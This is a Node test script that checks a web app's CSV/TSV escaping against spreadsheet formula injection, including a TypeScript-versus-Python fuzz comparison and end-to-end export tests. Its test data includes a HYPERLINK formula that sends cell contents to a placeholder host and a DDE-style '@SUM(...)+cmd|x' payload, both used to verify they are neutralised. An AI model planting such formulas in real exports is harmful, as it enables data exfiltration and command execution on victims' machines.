// Spreadsheet formula injection (docs/contracts/csv-safety.md: src/lib/csvSafe.ts, src/py/sclab_web/csv_safe.py) in
// node, no DOM. Checks:
//   - the rule on the cases Python runs too (tests/csv-safety-cases.json, tests/py/test_csv_safety.py);
//   - TypeScript and Python give the same answer for thousands of generated values (python3, the module on its own);
//   - a real export (a result view's Download CSV) and a real copy (Copy genes), end to end;
//   - TSV export, datasets.csv and the mock's Export table go through it too.
//
//   node scripts/test-csv-safety.mjs
import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { build } from 'vite';
import { svelte } from '@sveltejs/vite-plugin-svelte';

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const out = mkdtempSync(join(process.env.TMPDIR ?? tmpdir(), 'csv-safety-'));
await build({
  configFile: false,
  root,
  logLevel: 'warn',
  publicDir: false,
  plugins: [svelte()],
  define: { __APP_VERSION__: JSON.stringify('0.1.0-dev.0') },
  ssr: { noExternal: true },
  build: { outDir: out, emptyOutDir: true, minify: false, ssr: join(root, 'scripts/csv-safety.entry.ts'), rollupOptions: { output: { format: 'es', entryFileNames: 'ui.js' } } },
});

globalThis.location = { protocol: 'http:', search: '?backend=mock', origin: 'http://localhost:5173', href: 'http://localhost:5173/?backend=mock' };
const store = new Map();
globalThis.localStorage = { getItem: (k) => store.get(k) ?? null, setItem: (k, v) => store.set(k, String(v)), removeItem: (k) => store.delete(k) };
// downloads: the file name and the blob
const saved = [];
let lastBlob = null;
URL.createObjectURL = (b) => ((lastBlob = b), 'blob:x');
URL.revokeObjectURL = () => {};
globalThis.document = {
  getElementById: () => null,
  createElement: () => {
    const a = { download: '', click: () => saved.push({ name: a.download, blob: lastBlob }), remove() {} };
    return a;
  },
  body: { appendChild() {} },
};
let clip = null;
Object.defineProperty(globalThis, 'navigator', {
  value: { platform: 'Linux x86_64', userAgent: 'node', onLine: true, clipboard: { writeText: async (t) => void (clip = t) } },
  configurable: true,
});

const U = await import(pathToFileURL(join(out, 'ui.js')).href);
const { csvSafe, tsvCell, lineList, tsvText, listCsv, resultViews, enrichmentViews, MockTableExport } = U;

let n = 0;
const eq = (got, want, what) => {
  n++;
  const a = JSON.stringify(got);
  const b = JSON.stringify(want);
  if (a !== b) throw new Error(`FAILED: ${what}\n  got  ${a}\n  want ${b}`);
};

// ---------------------------------------------------------------- the shared cases
const cases = JSON.parse(readFileSync(join(root, 'tests/csv-safety-cases.json'), 'utf8'));
for (const [v, want] of cases) eq(csvSafe(v), want, `csvSafe(${JSON.stringify(v)})`);
eq([-1.5e-10, -Infinity, NaN, -1234567890123456, true, null, undefined].map(csvSafe), [-1.5e-10, -Infinity, NaN, -1234567890123456, true, null, undefined], 'numbers and other non-text values are not touched');

// ---------------------------------------------------------------- the same rule in Python
const atoms = ['=', '+', '-', '@', '\t', '\r', '\n', ' ', '.', 'e', 'E', '0', '1', '9', 'i', 'n', 'f', 'a', 'N', 'inf', 'nan', 'inity', '{', '}', 'x', '_', ',', '"', "'", '/', 'é', 'İ', 'ſ', '١', '🧬'];
let seed = 1;
const rnd = (m) => (seed = (seed * 48271) % 2147483647) % m;
const fuzz = [];
for (let i = 0; i < 6000; i++) {
  const head = ['', '=', '-', '+', '@', '\t', '\r', '-inf', '+nan', '-infinity', '-1.', '+.', '-1e'][rnd(13)];
  const digits = i % 3 === 0; // number-like strings
  let s = head;
  for (let k = rnd(20); k > 0; k--) s += digits ? ['0', '1', '2', '.', 'e', '-', '+'][rnd(rnd(8) ? 3 : 7)] : atoms[rnd(atoms.length)];
  fuzz.push(s);
}
const py = 'import json, runpy, sys\nm = runpy.run_path(sys.argv[1])\njson.dump([m["cell"](v) for v in json.load(sys.stdin)], sys.stdout)';
const fromPy = JSON.parse(execFileSync('python3', ['-I', '-c', py, join(root, 'src/py/sclab_web/csv_safe.py')], { input: JSON.stringify(fuzz), maxBuffer: 1 << 26 }).toString());
const differ = fuzz.filter((v, i) => csvSafe(v) !== fromPy[i]);
eq(differ.slice(0, 5), [], 'TypeScript and Python agree on generated values');
const escaped = fuzz.filter((v) => csvSafe(v) !== v).length;
eq([escaped > 500, fuzz.length - escaped > 500], [true, true], 'the generated values exercise both answers');

// ---------------------------------------------------------------- TSV cells and lists
const link = '=HYPERLINK("http://x/?"&A1,"c")';
eq(tsvCell('\t123456789012345'), "' 123456789012345", 'a leading tab: the rule first, then the tab becomes a space');
eq(lineList(['CD4+', link, 'abc\n=HYPERLINK(1)']), `CD4+\n'${link}\nabc =HYPERLINK(1)`, 'one value per line: escaped, no value starts a new line');
eq(tsvText(['term', '@SUM(A1:A9)+cmd|x'], [[link, -0.000123456789]]), `term\t'@SUM(A1:A9)+cmd|x\n'${link}\t-0.000123456789\n`, 'Export TSV');

// ---------------------------------------------------------------- a real export: a result view's Download CSV
const view = {
  type: 'table',
  title: 'top',
  download_name: 'top_genes',
  columns: ['gene', '@SUM(A1:A9)+cmd|x', 'note'],
  rows: [
    [link, -1.5e-10, '-/- KO'],
    ['CD4+', '-Infinity', '\r=1+1+1+1+1+1'],
    ['=1+1', 'NaN', 'a\r=HYPERLINK(1)'],
  ],
  total_rows: 3,
};
eq(await resultViews.download({ result: 'r', viewer: 'v', label: 'top', entry_index: 0, view }), true, 'Download CSV runs');
eq(saved.at(-1).name, 'top_genes.csv', 'saved under the download name');
eq(
  await saved.at(-1).blob.text(),
  `gene,'@SUM(A1:A9)+cmd|x,note\n"'=HYPERLINK(""http://x/?""&A1,""c"")",-1.5e-10,-/- KO\nCD4+,-Infinity,"'\r=1+1+1+1+1+1"\n=1+1,NaN,"a\r=HYPERLINK(1)"\n`,
  'escaped before quoting; numbers and short labels as they are',
);

// ---------------------------------------------------------------- a real copy: Copy genes
await enrichmentViews.copyGenes(['CD3E', link, '-0.000123456789']);
eq(clip, `CD3E\n'${link}\n-0.000123456789`, 'Copy genes');

// ---------------------------------------------------------------- datasets.csv and the mock's Export table
const list = listCsv([{ name: link, shape: [10, 20], species: '\r=1+1+1+1+1+1', reference: '-/- KO', status: 'ok', opened: 0 }]);
eq(list.split('\n')[1], `"'=HYPERLINK(""http://x/?""&A1,""c"")",10,20,"'\r=1+1+1+1+1+1",-/- KO,ok,`, 'Export list');
const frame = { index: ['@SUM(A1:A9)+cmd|x'], cols: [{ name: 'kind', values: [link] }] };
const csv = new MockTableExport().csv(frame, [], { table: 'obs', rows: 'all', columns: ['kind'], barcodes: 'merged', samples: null }, [0]);
eq(csv.text, `barcode,kind\n'@SUM(A1:A9)+cmd|x,"'=HYPERLINK(""http://x/?""&A1,""c"")"\n`, "the mock's Export table");

console.log(`csv safety: ${n} checks passed`);
process.exit(0);
